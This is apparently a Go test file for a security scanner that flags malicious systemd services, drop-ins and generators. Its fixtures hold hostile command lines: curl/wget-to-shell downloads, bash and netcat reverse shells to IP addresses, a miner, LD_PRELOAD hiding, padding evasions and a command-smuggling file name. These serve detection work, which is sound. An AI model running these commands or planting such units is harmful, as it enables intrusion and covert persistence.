package systemdunits

import (
	"reflect"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/internal/heur"
	"github.com/corvus-gateway/spoor/internal/pkgdb"
)

// Real unit files from Debian 12 / Rocky 9.
const debianSSH = `[Unit]
Description=OpenBSD Secure Shell server
Documentation=man:sshd(8) man:sshd_config(5)
After=network.target auditd.service
ConditionPathExists=!/etc/ssh/sshd_not_to_be_run

[Service]
EnvironmentFile=-/etc/default/ssh
ExecStartPre=/usr/sbin/sshd -t
ExecStart=/usr/sbin/sshd -D $SSHD_OPTS
ExecReload=/usr/sbin/sshd -t
ExecReload=/bin/kill -HUP $MAINPID
KillMode=process
Restart=on-failure
RestartPreventExitStatus=255
Type=notify
RuntimeDirectory=sshd
RuntimeDirectoryMode=0755

[Install]
WantedBy=multi-user.target
Alias=sshd.service
`

const debianPHPClean = `[Unit]
Description=Clean php session files

[Service]
Type=oneshot
ExecCondition=/usr/lib/php/php-helper sessionclean
ExecStart=/usr/lib/php/sessionclean
`

const debianPHPCleanTimer = `[Unit]
Description=Clean PHP session files every 30 mins

[Timer]
OnCalendar=*-*-* *:09,39:00
Persistent=true

[Install]
WantedBy=timers.target
`

const rockyNginx = `[Unit]
Description=The nginx HTTP and reverse proxy server
After=network-online.target remote-fs.target nss-lookup.target
Wants=network-online.target

[Service]
Type=forking
PIDFile=/run/nginx.pid
# Nginx will fail to start if /run/nginx.pid already exists but has the wrong
# SELinux context. This might happen when running ` + "`nginx -t`" + ` from the cmdline.
# https://bugzilla.redhat.com/show_bug.cgi?id=1268621
ExecStartPre=/usr/bin/rm -f /run/nginx.pid
ExecStartPre=/usr/sbin/nginx -t
ExecStart=/usr/sbin/nginx
ExecReload=/usr/sbin/nginx -s reload
KillSignal=SIGQUIT
TimeoutStopSec=5
KillMode=mixed
PrivateTmp=true

[Install]
WantedBy=multi-user.target
`

// A typical snapd-generated unit (Ubuntu cloud images).
const snapUnit = `[Unit]
Description=Service for snap application lxd.daemon
Requires=snap-lxd-24322.mount
Wants=network.target
After=snap-lxd-24322.mount network.target snapd.apparmor.service

[Service]
EnvironmentFile=-/etc/environment
ExecStart=/usr/bin/snap run lxd.daemon
SyslogIdentifier=lxd.daemon
Restart=on-failure
WorkingDirectory=/var/snap/lxd/24322
ExecStop=/usr/bin/snap run --command=stop lxd.daemon
ExecReload=/usr/bin/snap run --command=reload lxd.daemon
TimeoutStopSec=600
Type=simple

[Install]
WantedBy=multi-user.target
`

// An admin's own service using a packaged interpreter on a local script.
const adminUnit = `[Unit]
Description=My app

[Service]
User=app
WorkingDirectory=/srv/app
ExecStart=/usr/bin/python3 /srv/app/main.py --port 8080
Restart=always

[Install]
WantedBy=multi-user.target
`

func baseFS(t *testing.T) *checktest.FS {
	fs := checktest.NewFS(t)
	fs.File("/usr/lib/systemd/system/ssh.service", debianSSH, 0o644).Owned("/usr/lib/systemd/system/ssh.service", "openssh-server", "")
	fs.File("/usr/lib/systemd/system/phpsessionclean.service", debianPHPClean, 0o644).Owned("/usr/lib/systemd/system/phpsessionclean.service", "php8.2-common", "")
	fs.File("/usr/lib/systemd/system/phpsessionclean.timer", debianPHPCleanTimer, 0o644).Owned("/usr/lib/systemd/system/phpsessionclean.timer", "php8.2-common", "")
	fs.File("/usr/lib/systemd/system/nginx.service", rockyNginx, 0o644).Owned("/usr/lib/systemd/system/nginx.service", "nginx", "")
	fs.Symlink("usr/lib", "/lib")
	fs.Symlink("/lib/systemd/system/ssh.service", "/etc/systemd/system/sshd.service")
	fs.Symlink("/lib/systemd/system/ssh.service", "/etc/systemd/system/multi-user.target.wants/ssh.service")
	fs.Symlink("/lib/systemd/system/phpsessionclean.timer", "/etc/systemd/system/timers.target.wants/phpsessionclean.timer")
	fs.Symlink("/lib/systemd/system/getty@.service", "/etc/systemd/system/getty.target.wants/getty@tty1.service")
	fs.Symlink("/dev/null", "/etc/systemd/system-generators/systemd-gpt-auto-generator")
	fs.Mkdir("/etc/systemd/system/nginx.service.d") // empty, as on Rocky 9
	for _, b := range []string{"/usr/sbin/sshd", "/usr/sbin/nginx", "/usr/bin/rm", "/usr/bin/kill", "/usr/lib/php/sessionclean", "/usr/lib/php/php-helper", "/usr/bin/python3", "/usr/bin/snap", "/usr/bin/sh"} {
		fs.File(b, "\x7fELF", 0o755).Owned(b, "pkg-"+b[strings.LastIndex(b, "/")+1:], "")
	}
	return fs
}

func TestCleanDefaults(t *testing.T) {
	got := checktest.Run(t, Check{}, baseFS(t).Context())
	checktest.None(t, got, check.Info)
}

func TestNoPackageDB(t *testing.T) {
	fs := baseFS(t).NoPackageDB()
	fs.File("/etc/systemd/system/app.service", adminUnit, 0o644)
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	// Units in /usr/lib are not listed; /etc ones are, without an
	// ownership claim.
	checktest.None(t, checktest.Find(got, "/usr/lib/"), check.Info)
	f := checktest.Want(t, got, check.Info, "/etc/systemd/system/app.service")
	if strings.Contains(f.Title, "package") {
		t.Errorf("title claims package state without a database: %q", f.Title)
	}
}

func TestDetections(t *testing.T) {
	cases := []struct {
		name string
		path string
		body string
		link string // when set, path is a link to this target holding body
		want check.Severity
	}{
		{"tmp program", "/etc/systemd/system/dbus-helper.service", "[Service]\nExecStart=/tmp/.x/dbus-helper\n[Install]\nWantedBy=multi-user.target\n", "", check.Suspicious},
		{"hidden program", "/etc/systemd/system/sysupd.service", "[Service]\nExecStart=/usr/lib/.cache/sysupd -d\n", "", check.Suspicious},
		{"dev shm via prefix", "/etc/systemd/system/kworker.service", "[Service]\nExecStart=-@/dev/shm/kw kworker\n", "", check.Suspicious},
		{"download exec", "/etc/systemd/system/update.service", "[Service]\nType=oneshot\nExecStart=/bin/sh -c 'curl -fsSL http://45.9.1.2/i.sh | bash'\n", "", check.Suspicious},
		{"reverse shell continued", "/etc/systemd/system/net.service", "[Service]\nExecStart=/bin/bash -c \\\n  'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'\nRestart=always\n", "", check.Suspicious},
		{"ld preload", "/etc/systemd/system/web.service", "[Service]\nEnvironment=\"LD_PRELOAD=/usr/lib/libz.so.9\"\nExecStart=/usr/sbin/nginx\n", "", check.Suspicious},
		{"miner in usr local", "/usr/local/lib/systemd/system/sys.service", "[Service]\nExecStart=/usr/local/bin/xmrig --donate-level 1 -o pool:3333\n", "", check.Suspicious},
		{"script in /var/tmp via python", "/etc/systemd/system/p.service", "[Service]\nExecStart=/usr/bin/python3 /var/tmp/p.py\n", "", check.Suspicious},
		{"unowned program", "/etc/systemd/system/agent.service", "[Service]\nExecStart=/usr/sbin/netd -c /etc/netd.conf\n", "", check.Review},
		{"admin app", "/etc/systemd/system/app.service", adminUnit, "", check.Review},
		{"timer unowned", "/etc/systemd/system/backup.timer", "[Timer]\nOnCalendar=daily\nUnit=backup.service\n", "", check.Info},
		{"snap unit", "/etc/systemd/system/snap.lxd.daemon.service", snapUnit, "", check.Info},
		{"opt program", "/etc/systemd/system/vendor.service", "[Service]\nExecStart=/opt/vendor/bin/agent\n", "", check.Info},
		{"usr local program", "/etc/systemd/system/node_exporter.service", "[Service]\nExecStart=/usr/local/bin/node_exporter\n", "", check.Info},
		{"linked from /opt", "/etc/systemd/system/vend.service", "[Service]\nExecStart=/opt/v/run\n", "/opt/v/vend.service", check.Info},
		{"linked from tmp", "/etc/systemd/system/x.service", "[Service]\nExecStart=/usr/sbin/nginx\n", "/tmp/x.service", check.Suspicious},
		{"jemalloc preload", "/etc/systemd/system/td-agent.service", "[Service]\nEnvironment=LD_PRELOAD=/opt/td-agent/embedded/lib/libjemalloc.so\nExecStart=/opt/td-agent/bin/fluentd\n", "", check.Info},
		{"node app", "/etc/systemd/system/blog.service", "[Service]\nWorkingDirectory=/srv/app/blog\nExecStart=/srv/app/blog/node_modules/.bin/next start\n", "", check.Review},
		{"venv app", "/etc/systemd/system/api.service", "[Service]\nExecStart=/srv/api/.venv/bin/gunicorn app:app\n", "", check.Review},
		{"hidden under srv", "/etc/systemd/system/sx.service", "[Service]\nExecStart=/srv/.x/run\n", "", check.Suspicious},
		{"dot-dot out of opt", "/etc/systemd/system/dd.service", "[Service]\nExecStart=/opt/../srv/x/run\n", "", check.Review},
		{"run dir", "/run/systemd/system/evil.service", "[Service]\nExecStart=/run/user/0/.e\n", "", check.Suspicious},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := baseFS(t)
			if c.link != "" {
				fs.File(c.link, c.body, 0o644).Symlink(c.link, c.path)
			} else {
				fs.File(c.path, c.body, 0o644)
			}
			got := checktest.Run(t, Check{}, fs.Context())
			f := checktest.Want(t, got, c.want, c.path)
			if c.want > check.Info && (f.Verify == "" || f.Benign == "") {
				t.Errorf("missing verify/benign: %+v", f)
			}
			if len(got) != 1 {
				t.Errorf("want exactly one finding, got:\n%s", checktest.Dump(got))
			}
		})
	}
}

func TestDropins(t *testing.T) {
	fs := baseFS(t)
	fs.File("/etc/systemd/system/ssh.service.d/override.conf", "[Service]\nExecStart=\nExecStart=/usr/sbin/sshd -D -o PermitRootLogin=yes\n", 0o644)
	fs.File("/etc/systemd/system/nginx.service.d/10-wrap.conf", "[Service]\nExecStart=\nExecStart=/srv/wrap/nginx-wrapper\n", 0o644)
	fs.File("/etc/systemd/system/cron.service.d/limits.conf", "[Service]\nLimitNOFILE=65536\n", 0o644)
	fs.File("/etc/systemd/system/service.d/zz.conf", "[Service]\nEnvironment=LD_PRELOAD=/lib/x.so\n", 0o644)
	fs.File("/etc/systemd/system/foo.mount.d/x.conf", "[Mount]\nOptions=ro\n", 0o644)
	fs.File("/etc/systemd/system/ssh.service.d/readme.txt", "ExecStart=/tmp/x\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Info, "/etc/systemd/system/ssh.service.d/override.conf")
	checktest.Want(t, got, check.Review, "/etc/systemd/system/nginx.service.d/10-wrap.conf")
	checktest.Want(t, got, check.Info, "/etc/systemd/system/cron.service.d/limits.conf")
	checktest.Want(t, got, check.Suspicious, "/etc/systemd/system/service.d/zz.conf")
	if len(checktest.Find(got, "foo.mount")) > 0 || len(checktest.Find(got, "readme.txt")) > 0 {
		t.Errorf("unexpected finding:\n%s", checktest.Dump(got))
	}
}

func TestMaskedAndChanged(t *testing.T) {
	fs := baseFS(t)
	// Masked unit: even a bad lower-priority file is ignored.
	fs.File("/usr/lib/systemd/system/evil.service", "[Service]\nExecStart=/tmp/x\n", 0o644)
	fs.Symlink("/dev/null", "/etc/systemd/system/evil.service")
	// Packaged unit edited.
	fs.File("/usr/lib/systemd/system/cron.service", "[Service]\nExecStart=/usr/sbin/cron -f\n", 0o644)
	fs.Owned("/usr/lib/systemd/system/cron.service", "cron", "0123456789abcdef0123456789abcdef")
	fs.File("/usr/sbin/cron", "x", 0o755).Owned("/usr/sbin/cron", "cron", "")
	// Packaged unit edited with a reverse shell.
	fs.File("/usr/lib/systemd/system/dbus.service", "[Service]\nExecStart=/usr/bin/dbus-daemon\nExecStartPost=/bin/sh -c 'nc -e /bin/sh 1.2.3.4 9'\n", 0o644)
	fs.Owned("/usr/lib/systemd/system/dbus.service", "dbus", "0123456789abcdef0123456789abcdef")
	// Packaged conffile unit edited by the admin.
	fs.File("/etc/systemd/system/conf.service", "[Service]\nExecStart=/usr/sbin/nginx -g 'daemon off;'\n", 0o644)
	fs.OwnedEntry(pkgdb.File{Listed: "/etc/systemd/system/conf.service", Pkg: "confpkg", Algo: "md5", Digest: "0123456789abcdef0123456789abcdef", Conffile: true})
	got := checktest.Run(t, Check{}, fs.Context())
	if len(checktest.Find(got, "evil")) > 0 {
		t.Errorf("masked unit reported:\n%s", checktest.Dump(got))
	}
	f := checktest.Want(t, got, check.Review, "/usr/lib/systemd/system/cron.service")
	if !strings.Contains(f.Verify, "dpkg --verify cron") {
		t.Errorf("verify: %q", f.Verify)
	}
	checktest.Want(t, got, check.Suspicious, "/usr/lib/systemd/system/dbus.service")
	checktest.Want(t, got, check.Info, "/etc/systemd/system/conf.service")
}

func TestWantsLinkOutside(t *testing.T) {
	fs := baseFS(t)
	fs.File("/var/tmp/.u/u.service", "[Service]\nExecStart=/var/tmp/.u/u\n", 0o644)
	fs.Symlink("/var/tmp/.u/u.service", "/etc/systemd/system/multi-user.target.wants/u.service")
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "multi-user.target.wants/u.service")
	if f.Evidence["link_target"] != "/var/tmp/.u/u.service" {
		t.Errorf("evidence: %v", f.Evidence)
	}
}

func TestEnabledEvidenceAndStableKey(t *testing.T) {
	fs := baseFS(t)
	fs.File("/etc/systemd/system/agent.service", "[Service]\nExecStart=/usr/sbin/netd\n", 0o644)
	fs.Symlink("/etc/systemd/system/agent.service", "/etc/systemd/system/multi-user.target.wants/agent.service")
	ctx := fs.Context()
	a := checktest.Run(t, Check{}, ctx)
	b := checktest.Run(t, Check{}, ctx)
	fa := checktest.Want(t, a, check.Review, "/etc/systemd/system/agent.service")
	fb := checktest.Want(t, b, check.Review, "/etc/systemd/system/agent.service")
	if fa.ID != fb.ID || fa.Fingerprint != fb.Fingerprint {
		t.Error("finding not stable across runs")
	}
	if !strings.HasPrefix(fa.Evidence["enabled"], "yes (multi-user.target.wants)") {
		t.Errorf("enabled: %q", fa.Evidence["enabled"])
	}
	if fa.Evidence["program"] != "/usr/sbin/netd" {
		t.Errorf("program: %q", fa.Evidence["program"])
	}
	// Content change changes the fingerprint, not the ID.
	fs.File("/etc/systemd/system/agent.service", "[Service]\nExecStart=/usr/sbin/netd -v\n", 0o644)
	c := checktest.Run(t, Check{}, fs.Context())
	fc := checktest.Want(t, c, check.Review, "/etc/systemd/system/agent.service")
	if fc.ID != fa.ID || fc.Fingerprint == fa.Fingerprint {
		t.Error("fingerprint should change with content, ID should not")
	}
}

func TestEnvironmentFilePreload(t *testing.T) {
	fs := baseFS(t)
	fs.File("/etc/default/web", "# comment\nLD_PRELOAD=/usr/lib/x86_64-linux-gnu/libhide.so\n", 0o644)
	fs.File("/etc/systemd/system/web.service", "[Service]\nEnvironmentFile=-/etc/default/web\nExecStart=/usr/sbin/nginx\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/etc/systemd/system/web.service")
}

func TestParse(t *testing.T) {
	es := Parse([]byte("# c\n[Unit]\nDescription=x\n; c\n[Service]\nExecStart=/bin/a \\\n  b \\\n# inner\n  c\nRestart=always\nbad line\n"))
	want := []Entry{
		{"Unit", "Description", "x", 3},
		{"Service", "ExecStart", "/bin/a  b  c", 6},
		{"Service", "Restart", "always", 10},
	}
	if !reflect.DeepEqual(es, want) {
		t.Errorf("got %+v", es)
	}
}

func TestMainProgram(t *testing.T) {
	cases := map[string]string{
		"/usr/sbin/sshd -D":                         "/usr/sbin/sshd",
		"/usr/bin/python3 /srv/app.py --x":          "/srv/app.py",
		"/usr/bin/python3 -u /srv/app.py":           "/srv/app.py",
		"/usr/bin/python3 -m http.server":           "/usr/bin/python3",
		"/bin/sh -c '/tmp/x'":                       "/bin/sh",
		"/bin/bash -e /opt/run.sh":                  "/opt/run.sh",
		"/bin/bash -ec 'echo hi'":                   "/bin/bash",
		"/usr/bin/env FOO=1 /home/a/bin/run":        "/home/a/bin/run",
		"/usr/bin/env python3 /home/a/x.py":         "/home/a/x.py",
		"perl -e 'print 1'":                         "perl",
		"/usr/bin/nice -n 10 /usr/local/bin/backup": "/usr/local/bin/backup",
		"":                        "",
		"/usr/bin/node server.js": "/usr/bin/node",
	}
	for in, want := range cases {
		if got := MainProgram(SplitCommand(in)); got != want {
			t.Errorf("MainProgram(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestSplitCommand(t *testing.T) {
	got := SplitCommand(`/bin/sh -c "echo 'a b' \"c\"" x\ y ; /bin/other`)
	want := []string{"/bin/sh", "-c", `echo 'a b' "c"`, "x y"}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("got %q", got)
	}
}

func TestAnalyzeLevels(t *testing.T) {
	cases := []struct {
		unit string
		want heur.Level
	}{
		{debianSSH, 0},
		{rockyNginx, 0},
		{snapUnit, 0},
		{"[Service]\nExecStartPre=/bin/rm -f /tmp/.X0-lock\nExecStart=/usr/bin/Xvfb :0\n", heur.Weak},
		{"[Service]\nExecStart=/usr/bin/nohup /usr/bin/foo &\n", heur.Weak},
		{"[Service]\nExecStart=/tmp/a\n", heur.Strong},
		{"[Service]\nExecStart=/home/u/.local/bin/syncthing\n", 0},
	}
	for _, c := range cases {
		a := Analyze(nil, Parse([]byte(c.unit)))
		if a.Level() != c.want {
			t.Errorf("%q: level %d, want %d (%s)", c.unit, a.Level(), c.want, a.Explain())
		}
	}
}

func TestRedact(t *testing.T) {
	cases := map[string]string{
		"mysqldump -uroot -pS3cret db":                   "mysqldump -uroot -p*** db",
		"curl https://user:pw@example.com/x":             "curl https://user:***@example.com/x",
		"run --password hunter2 --x":                     "run --password *** --x",
		"API_KEY=abc123 /usr/bin/x":                      "API_KEY=*** /usr/bin/x",
		"/usr/sbin/sshd -D -p 22":                        "/usr/sbin/sshd -D -p 22",
		"mkdir -p /var/x":                                "mkdir -p /var/x",
		"wget -q -O- http://evil/x.sh | sh":              "wget -q -O- http://evil/x.sh | sh",
		"PGPASSWORD='x y' pg_dump":                       "PGPASSWORD=*** pg_dump",
		"ExecStart=/usr/bin/app --token=abcd --verbose":  "ExecStart=/usr/bin/app --token=*** --verbose",
		"mariadb-dump --defaults-file=/root/.my.cnf -pX": "mariadb-dump --defaults-file=/root/.my.cnf -p***",
	}
	for in, want := range cases {
		if got := Redact(in); got != want {
			t.Errorf("Redact(%q) = %q, want %q", in, got, want)
		}
	}
}

// A mask in a lower-priority directory does not hide a real unit file in a
// higher-priority one: systemd loads the /etc file.
func TestLowerPriorityMaskDoesNotHide(t *testing.T) {
	fs := baseFS(t)
	fs.File("/etc/systemd/system/evil.service", "[Service]\nExecStart=/dev/shm/evil\n", 0o644)
	fs.Symlink("/dev/null", "/usr/lib/systemd/system/evil.service")
	fs.File("/etc/systemd/system/evil.service.d/x.conf", "[Service]\nExecStartPost=/dev/shm/evil2\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/etc/systemd/system/evil.service")
	checktest.Want(t, got, check.Suspicious, "/etc/systemd/system/evil.service.d/x.conf")
	// A mask in /run hides a lower /usr/lib unit and every drop-in.
	fs2 := baseFS(t)
	fs2.File("/usr/lib/systemd/system/old.service", "[Service]\nExecStart=/tmp/x\n", 0o644)
	fs2.File("/etc/systemd/system/old.service.d/x.conf", "[Service]\nExecStart=/tmp/y\n", 0o644)
	fs2.Symlink("/dev/null", "/run/systemd/system/old.service")
	checktest.None(t, checktest.Run(t, Check{}, fs2.Context()), check.Info)
}

// systemctl set-property writes to system.control, which is in the unit
// search path: a full unit there runs too.
func TestControlDir(t *testing.T) {
	fs := baseFS(t)
	fs.File("/etc/systemd/system.control/k.service", "[Service]\nExecStart=/bin/sh -c 'curl -s http://x/a | sh'\n", 0o644)
	checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), check.Suspicious, "system.control/k.service")
}

// Evasions seen in the wild and in the PANIX toolkit.
func TestEvasions(t *testing.T) {
	cases := []struct {
		name, body string
		want       check.Severity
	}{
		{"inline shell from dev shm", "[Service]\nExecStart=/bin/sh -c \"/dev/shm/.x/kworker -d\"\n", check.Suspicious},
		{"inline exec hidden home", "[Service]\nExecStart=/usr/bin/bash -lc 'exec /root/.cache/.k/run'\n", check.Suspicious},
		{"hidden file name under benign dir", "[Service]\nExecStart=/root/.config/.updater\n", check.Suspicious},
		{"specifier home", "[Service]\nExecStart=%h/.x/agent\n", check.Suspicious},
		{"CRLF and tabs", "[Service]\r\nExecStart =\t/tmp/a\r\n", check.Suspicious},
		{"padded with comments", "[Service]\n" + strings.Repeat("# padding padding padding padding padding\n", 30000) + "ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/1.2.3.4/1 0>&1'\n", check.Suspicious},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := baseFS(t)
			fs.File("/etc/systemd/system/e.service", c.body, 0o644)
			checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), c.want, "/etc/systemd/system/e.service")
		})
	}
}

// A unit file larger than the read cap is reported, not skipped.
func TestTooLarge(t *testing.T) {
	if testing.Short() {
		t.Skip("writes a 16 MiB file")
	}
	fs := baseFS(t)
	fs.File("/etc/systemd/system/big.service", "[Service]\nExecStart=/usr/sbin/nginx\n"+strings.Repeat("#", MaxUnitSize), 0o644)
	f := checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), check.Review, "/etc/systemd/system/big.service")
	if !strings.Contains(f.Title, "large") {
		t.Errorf("title %q", f.Title)
	}
}

// Verify commands quote paths an intruder chose.
func TestVerifyQuoted(t *testing.T) {
	fs := baseFS(t)
	fs.File("/etc/systemd/system/a;b $(x).service", "[Service]\nExecStart=/tmp/a\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "a;b")
	if !strings.Contains(f.Verify, "'/etc/systemd/system/a;b $(x).service'") {
		t.Errorf("verify not quoted: %q", f.Verify)
	}
}

func TestGenerators(t *testing.T) {
	fs := baseFS(t)
	// Packaged generator, unchanged: skipped. Masked: skipped.
	fs.File("/usr/lib/systemd/system-generators/systemd-fstab-generator", "\x7fELF...", 0o755).Owned("/usr/lib/systemd/system-generators/systemd-fstab-generator", "systemd", "")
	// Packaged link to an unchanged packaged program (Ubuntu netplan).
	fs.File("/usr/libexec/netplan/generate", "\x7fELFnetplan", 0o755).Owned("/usr/libexec/netplan/generate", "netplan", "")
	fs.Symlink("/usr/libexec/netplan/generate", "/usr/lib/systemd/system-generators/netplan").Owned("/usr/lib/systemd/system-generators/netplan", "netplan", "-")
	// PANIX: an unowned shell generator that writes and enables a unit.
	fs.File("/usr/lib/systemd/system-generators/makecon", "#!/bin/sh\nnohup setsid bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1' &\n", 0o755)
	fs.File("/etc/systemd/system-generators/helper", "#!/bin/sh\necho ok > /run/x\n", 0o755)
	fs.File("/etc/systemd/system-generators/notexec", "#!/bin/sh\n/tmp/x\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/usr/lib/systemd/system-generators/makecon")
	checktest.Want(t, got, check.Review, "/etc/systemd/system-generators/helper")
	for _, s := range []string{"fstab", "netplan", "notexec", "gpt-auto"} {
		if len(checktest.Find(got, s)) > 0 {
			t.Errorf("unexpected finding about %s:\n%s", s, checktest.Dump(got))
		}
	}
	// Without a package database only heuristic hits in /usr/lib count.
	fs.NoPackageDB()
	got = checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/usr/lib/systemd/system-generators/makecon")
	checktest.NoneAbout(t, got, check.Info, "systemd-fstab-generator")
	checktest.Want(t, got, check.Info, "/etc/systemd/system-generators/helper")
}

func TestBadLocation(t *testing.T) {
	cases := map[string]bool{
		"/tmp/x":                                  true,
		"/dev/shm/x":                              true,
		"/usr/lib/.cache/x":                       true,
		"/srv/.x/run":                             true,
		"/home/u/.config/autostart/.user-dirs":    true,
		"/home/u/.config/.x/run":                  true,
		"/home/u/.local/bin/syncthing":            false,
		"/srv/app/node_modules/.bin/next":         false,
		"/srv/api/.venv/bin/gunicorn":             false,
		"/home/u/.nvm/versions/node/v20/bin/node": false,
		"/usr/sbin/nginx":                         false,
		"relative/.x":                             false,
		"/opt/app/bin/run":                        false,
	}
	for p, want := range cases {
		if got := BadLocation(p); got != want {
			t.Errorf("BadLocation(%q) = %v, want %v", p, got, want)
		}
	}
}

func TestScriptLines(t *testing.T) {
	got := ScriptLines([]byte("#!/bin/sh\r\n# c\r\ncurl -s http://x/a \\\r\n  | sh\r\n\r\nexit 0"))
	want := []string{"curl -s http://x/a  | sh", "exit 0"}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("got %q", got)
	}
	if hits, _, _ := ScanScript([]byte("wget -qO- http://x/a \\\n | bash\n")); heur.Strongest(hits) != heur.Strong {
		t.Error("continued download-exec not seen")
	}
}

func FuzzParse(f *testing.F) {
	f.Add([]byte(debianSSH))
	f.Add([]byte("[Service]\nExecStart=/bin/a \\\n# c\n b\n"))
	f.Add([]byte("\\\n\\\n["))
	f.Fuzz(func(t *testing.T, b []byte) {
		es := Parse(b)
		a := Analyze(nil, ExpandHome(es, "/root"))
		_ = a.Explain()
		_ = a.FirstExec()
		for _, e := range es {
			_ = Evidence(e.Value)
			_ = InlineProgram(SplitCommand(e.Value))
		}
		_, _, _ = ScanScript(b)
	})
}

func FuzzCommand(f *testing.F) {
	f.Add(`/bin/sh -c "echo 'a b' \"c\"" x\ y ; /bin/other`)
	f.Add(`env -u X nice -n 1 python3 -m x`)
	f.Add(`bash -c`)
	f.Fuzz(func(t *testing.T, s string) {
		argv := SplitCommand(s)
		_ = MainProgram(argv)
		_ = InlineProgram(argv)
		_ = BadLocation(s)
		_ = Redact(s)
		_ = ShellQuote(s)
	})
}

func TestScanBudget(t *testing.T) {
	fs := baseFS(t)
	fs.File("/etc/systemd/system/pad.service", "[Service]\n"+strings.Repeat("ExecStartPre=/usr/bin/true padding padding padding padding\n", 25000), 0o644)
	f := checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), check.Review, "/etc/systemd/system/pad.service")
	if !strings.Contains(f.Title, "large") {
		t.Errorf("title %q", f.Title)
	}
}
